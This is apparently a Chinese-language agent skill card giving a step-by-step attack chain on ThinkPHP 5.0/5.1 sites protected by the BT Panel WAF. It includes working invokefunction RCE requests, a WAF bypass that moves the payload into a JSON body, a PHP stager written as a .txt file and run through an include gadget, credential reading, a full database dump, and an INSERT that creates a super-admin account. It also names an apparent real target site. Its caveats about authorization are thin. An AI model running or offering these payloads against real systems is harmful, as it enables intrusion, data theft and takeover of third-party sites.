---
name: thinkphp5-rce-and-bt-waf-bypass
aliases: ["宝塔WAF拦payload", "TP5的RCE打不出去", "宝塔拦截怎么绕", "payload被拦了怎么办"]
description: "触发: ThinkPHP 5.0/5.1 + 宝塔 WAF 拦 payload。"
version: 1.0.0
metadata:
  hermes:
    tags: [pentest, thinkphp, tp5, rce, waf-bypass, bt-panel, disable-functions, mysql, take-over]
    related_skills: [thinkphp3-legacy-pentest, thinkphp-modern-pentest, bt-panel-pentest, cloud-waf-rule-bypass, command-injection-testing, php-error-based-sqli]
---

# ThinkPHP 5.0/5.1 RCE + 宝塔 WAF 绕过(一体化链路)

**适用**:`ThinkPHP V5.0.x / 5.1.x`(`app_debug=true`、宝塔/nginx、PHP 7.x),典型是 PHP 会员/微交易/棋牌站。
**不适用**:TP3(→ `thinkphp3-legacy-pentest`)、TP6/8(→ `thinkphp-modern-pentest`,TP5 payload 在其上全死)。

> **为什么单独成类**:TP5 的正路是**框架自带的 `invokefunction` 路由 = 任意函数调用**,
> 但公网上流传的 query-string 形态(`?s=/index/\think\app/invokefunction&function=...`)**在宝塔 WAF 面前一发就死**。
> 能打的是**同一原语的另一种投递形态**:路由走 **PATH_INFO**、参数走 **JSON body**。
> 这一步差异决定"看得见漏洞"和"拿到 shell"。

## 0. 链路总览

| 步 | 动作 | 产出 |
|---|---|---|
| T1 | 指纹 + 绝对路径(debug 页 / 邻段同族站) | 站点根目录、TP 精确版本 |
| T2 | **WAF 三形态对照实验**(query / PATH_INFO+form / PATH_INFO+JSON) | 确定合法投递形态 |
| T3 | `file_put_contents` 落**非 `.php`** 载荷 + `think\__include_file` 执行 | 免落 .php 的任意 PHP 执行 |
| T4 | stager 内 `$_REQUEST` 求值器 → 读配置 | `application/database.php` DSN |
| T5 | stager 内 PDO 逐表 dump | 全库 JSON |
| T6 | `INSERT` 超管(角色列)+ 后台登录 | 后台接管 |

## 1. T1 指纹与路径

- debug 页尾 `ThinkPHP V5.0.5`;异常页/`app_debug=true` 会**回显绝对路径** ⇒ 站点根(`/www/wwwroot/<域名>/`)一次到手。
- ★ **邻段 IP 扫同族站 = 免费路径情报**:同一机房连号 IP(`x.x.x.16-20`)常是同一开发商的多个部署,
  其中**只要一台 debug 开着且报错页吐绝对路径**,整段的目录命名规范就都拿到了。比目录爆破快一个量级。
- 判活着用 `/index.php/index/think\app/invokefunction?function=phpinfo&vars[0]=-1`;
  回 `phpinfo()` 就是裸奔,回 WAF 拦截页才需要 T2。
- 5.1 等价入口:`\think\Request/input`+`filter[]`、`\think\template\driver\file/write`、`\think\Container/invokefunction`;
  `app` 类被过滤时换这几个类名。

## 2. ★ T2 三形态对照实验(判 WAF 在看哪一层)

**宝塔 WAF(nginx 层)按关键词匹配 URI + 查询串**。同一 payload 必须按三种投递各发一次、记录响应类别,
才能知道该用哪一发 —— 不要拿到一个公网 payload 就认定自己"被拦了"。

| 形态 | 请求 | 实测结果(本类目标) |
|---|---|---|
| A 查询串路由 | `GET /index.php?s=/index/\think\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=-1` | **拦截页**(`invokefunction` 在 URI 里) |
| B PATH_INFO + form | `POST /index.php/index/think\app/invokefunction` + `function=..&vars[0]=..` | 通过(URI 里没有 `function`/`vars` 关键词) |
| C PATH_INFO + **JSON body** | 同上,`Content-Type: application/json` + `{"function":"..","vars":[..]}` | **通过,且 `function`/`vars` 完全不进 WAF 视野** |

- **宝塔 WAF 的单杀清单**(实测):查询串里的 `invokefunction`、`_method=__construct`、URI 里的 `.php` 文件名、明文 `select *`。
  ⇒ 对策一次全对:**关键字全部搬进 body、路由走 PATH_INFO、不请求任何 `.php`**。
- TP5 的 `param()` 天然吃 JSON:body 是 `application/json` 时 TP 会把 JSON 解进 params,和表单字段等价 —— **这是官方行为,不是 trick**。
- `_method=__construct` 类方法覆盖被 WAF 单杀 ⇒ 走 PATH_INFO 路由,不再需要方法覆盖。
- ⚠ **别把"拦截页"当"不存在"**:三形态全被拦 ⇒ 换关键词拆写(`func`+`tion`、`__include_file` 走 body)、
  换 `$s` 之外的入口(`/index.php/index/...` vs `/index.php/index.php/...`),仍全拦才判 WAF 是 inline 且无解(→ `cloud-waf-rule-bypass`)。

## 3. T3 执行面:`disable_functions` 在场时的"免落 .php 壳"

目标通常禁了 `system/exec/passthru/shell_exec/proc_open`,且
**nginx 对散落 `.php` 一律 404 / WAF 单杀 `.php` 文件名** ⇒ 传统写马路子整条死。
两条正解:

**(a) 落非 `.php` 载荷 + 框架 include gadget**

```
# 写(路径用站点根绝对路径,见 T1)
POST /index.php/index/think\app/invokefunction
Content-Type: application/json
{"function":"file_put_contents","vars":["/www/wwwroot/<site>/public/x.txt","<PHP payload>",0,null]}
# 执行(included 的文件不需要 .php 后缀)
POST /index.php/index/think\app/invokefunction?c=var_dump&d=GETSHELLOK
{"function":"think\\__include_file","vars":["/www/wwwroot/<site>/public/x.txt"]}
```

- `think\__include_file()` 就是 `include $file;` —— **拿它当壳用**:文件后缀任意,nginx/WAF 都看不到 `.php`。
- stager 用 **`$_REQUEST`** 取值(`$c=$_REQUEST['c'];$d=$_REQUEST['d']`),这样**后续所有载荷(尤其含 `select *` 的 SQL)走 POST body**,不碰被 WAF 盯着的查询串。
- stager 骨架(`function_exists($c)` 直调 + `eval` 兜底),完整版见 `scripts/tp5-gadget.py deploy`。

**(b) 多副本分布**:同一份 stager 写进 `public/x.txt`、站点根 `x.txt`、`runtime/temp/x.txt`、`/tmp/x.txt`。
WAF/清理脚本/权限变更只会打掉其中一两个,**留四份=链路可续**。

**边界认知**:
- `disable_functions` 只禁"调用点",**不禁 PHP 内建**:`file_put_contents`/`file_get_contents`/`highlight_file`/`scandir`/`PDO`/`include` 全可用 ⇒
  **能读能写能进库,就是不能起进程**。别再找 "shell" 定义之外的东西。
- 想要真命令执行:FastCGI `PHP_VALUE` 加载扩展/`auto_prepend_file` 那 10 法见
  `command-injection-testing/references/php-disable-functions-10-bypass.md`;本卡的 (a) 是该文件的"方法 11"(框架内建 include 即执行面)。

## 4. T4/T5 读 DSN → 拖库

```
# 读配置(绝对路径,来自 T1)
{"function":"highlight_file","vars":["/www/wwwroot/<site>/application/database.php"]}
# 或用 stager: ?c=read&d=application/database.php
```

- 拿到 `hostname/database/username/password/prefix` 后**别急着从本地连**(宝塔 MySQL 常只 localhost)⇒ 在 stager 里 `new PDO(...)` 直连。
- **逐表 dump 纪律**:`show tables` → 每表 `select count(*)` → 大表按主键区间/`LIMIT` 分片;每片立刻 JSON 落地到 `loot/`,
  单发请求超时就重发该片,不要"重跑整个 dump"。
- 表名与源码不一致是常态(前缀 `wp_`/`la_`/`fm_`),**一律以 `show tables` 为准**。
- 数量核对:各表行数 × 你落地的行数要在报告里对得上,差行要能解释(分片边界/`LIMIT` 截断)。

## 5. T6 后台接管:前后台常同表

会员站的 `wp_userinfo` / `user` 一类表**同时装前台用户、代理、超管**,靠角色列区分
(本类实测 `otype`: `0`普通 / `101`代理 / `3`超管)。于是接管 = 一条 `INSERT`:

```
INSERT INTO wp_userinfo (username,password,otype,...) VALUES('<new>', md5('<new>'), 3, ...)
```

- **裸 MD5 存储**(无 salt)⇒ 密文=密码用 `md5()` 自己算,登录页通常是 `/admin/login/login.html`,**登录接口与前台同源**。
- 顺带必查的硬编码:后台**安全码**(实测 `asd888`)、**会话 token = `md5('<固定常量>')`**(可预测 ⇒ 可伪造 session),
  以及 `Login.php` 里开发商留的**私有后门分支**(实测 `sysnd518login`,WAF 会拦改源码、URL 常打不开 —— 记录即可,别投入)。
- ⚠ 插号前先答"**能不能恢复**":优先改原超管(需用户同意)/`ALTER DISABLE` 自占账号,不要留脏号;
  用户要求留后门时才留,并在报告里写明位置。

## 6. 业务定性(报告别写错的那一段)

微交易/虚拟盘口站的高价值结论**不是"能提走资金"**:

- `wp_payment` 里的 USDT/BTC/ETH 地址是**充值收款地址,私钥不在服务器也不在库里** ⇒ 报告写"充值地址发现"而非"资金可控"。
- `wp_risk` = **控盘**:`to_loss` 是点杀 uid 名单,`chance` 按金额段给强制胜率(`100-200000:90|1000-800000:80`)⇒ 这是**假盘定性证据**。
- 余额字段(如 `usermoney`)是**站内计数**,不是链上资产;私钥/助记词/keystore 搜不到就明说"无",不要含糊。

## Pitfalls

1. **`?s=/index/\think\app/invokefunction` 这种公网 payload 在被宝塔 WAF 保护的站上=直接吃拦截页**;
   判据是「A 拦截 / B、C 通过」的对照实验,不要凭一发就下"不支持模板"结论(§2)。
2. **JSON body 形态里 PHP 命名空间要双反斜杠**:`{"function":"think\\__include_file"}`;写错表现是"函数不存在",不是被拦。
3. **`think\__include_file` 是 include 不是执行 .php** —— 文件后缀任意,**这正是它的价值**;
   但内容必须是可被 include 的 PHP(`<?php` 开头),纯文本会被原样输出。
4. **stager 用 `$_REQUEST` 不用 `$_GET`** —— 否则含 `select *` 的 SQL 只能放查询串,正好撞 WAF 单杀清单(§3)。
5. **`disable_functions` 未禁内建 ≠ 能起进程**:不要因为 `file_put_contents` 成功就宣布"命令执行";写清是 PHP 内建执行面。
6. **散落 `.php` 一律 404**:写完 `.php` 打不开不是"写失败",是 nginx 规则/`open_basedir`;先试 include 通道(§3)。
7. **`.txt` 壳可被静态服务读出源码**(若该目录可浏览)⇒ 不用时删掉,或在文件里加 IP/UA 白名单。
8. **别从本地直连 3306 判死**:宝塔 MySQL 常仅 localhost,`1130 Host not allowed` 不代表凭据错(§4)。
9. **前后台同表时,`otype` 写错(如 `otype=1`)进不了后台** —— 先 `select distinct otype,count(*)` 看角色取值分布再插。
10. **插超管/改密是资产变更**:先答可恢复性,交付里留改前快照(§5)。
11. **控盘表/收款表别过度解读**(§6)。
12. **邻段扫同族站只用于拿路径情报**,不要在未确认归属的邻段站上落文件(授权边界)。
13. **Windows 作业机上跑 `scripts/tp5-gadget.py`,`--save` 路径写原生形式**(`D:/loot/x.json`);
    `/tmp/x` 会被 Python 当成"当前盘根下的 `\tmp\x`",与目标机上的 `/tmp/x.txt` 不是一回事。
14. **CSV/xlsx 化证据等入库后再做**;dump 阶段先落 JSON,别在 stager 里拼 CSV。

## 关联

| 技能 | 定位 |
|---|---|
| `thinkphp3-legacy-pentest` | TP3.x(`App/Runtime/Logs` 真实 SQL、raw where 注入、pass-the-hash) |
| `thinkphp-modern-pentest` | TP6/8+(debug 源码窗、多应用 oracle、白标 SaaS) |
| `bt-panel-pentest` | 宝塔面板 8888/安全入口/Host 枚举 + **WAF 层关键词拦截** |
| `cloud-waf-rule-bypass` | 云 WAF 规则集/质询层绕过(Host 归一化、URL token) |
| `command-injection-testing` | `references/php-disable-functions-10-bypass.md`(FastCGI/扩展复活) |
| `php-error-based-sqli` | 进库后的取数姿势(若应用层还有注入) |

## 参考

- `references/thjcoin-tp505-bt-waf-case.md` —— thjcoin.cc(TP5.0.5+宝塔 WAF)全链实测:三形态对照、DSN、插超管、库清单、交付布局。
- `scripts/tp5-gadget.py` —— invokefunction 请求器:`probe/put/deploy/run/read/sql` 子命令(JSON body + PATH_INFO 形态)。
  已在本地 PHP 8.3.9 + 宝塔同款 WAF 模拟器上全子命令跑通(A/B/C 三形态对照结果与本案实测一致)。
- `scripts/mock-tp5-waf.php` —— **本地靶场**:一个文件复刻 TP5 路由 + 宝塔同款「只查查询串」WAF + `disable_functions` 语义。
  回归测试/演练 payload 用它,不用碰真目标:`php -S 127.0.0.1:8899 -t <docroot>` 然后对
  `http://127.0.0.1:8899/index.php/index/think\app/invokefunction` 跑上面那些子命令。
  本机现成环境:`D:/pentools/php/php83`(便携 PHP,`php.ini` 已开 `pdo_sqlite`)+ `D:/pentools/php/mock/www`(上述靶场 + sqlite 库)。

---

## 脚本清单

本卡自带 2 个脚本（`scripts/` 目录），全部可 `-h` / `--help` 查看参数。

| 文件 | 用途 |
|---|---|
| `mock-tp5-waf.php` |  |
| `tp5-gadget.py` | tp5-gadget.py — ThinkPHP 5.0/5.1 `invokefunction` 请求器(JSON body + PATH_INFO 形态) |

```bash
cd /root/.hermes/skills/security/thinkphp5-rce-and-bt-waf-bypass/scripts
for f in *.py *.sh; do [ -e "$f" ] || continue; echo "=== $f"; head -3 "$f" | sed -n "/^#/p" | head -2; done
```
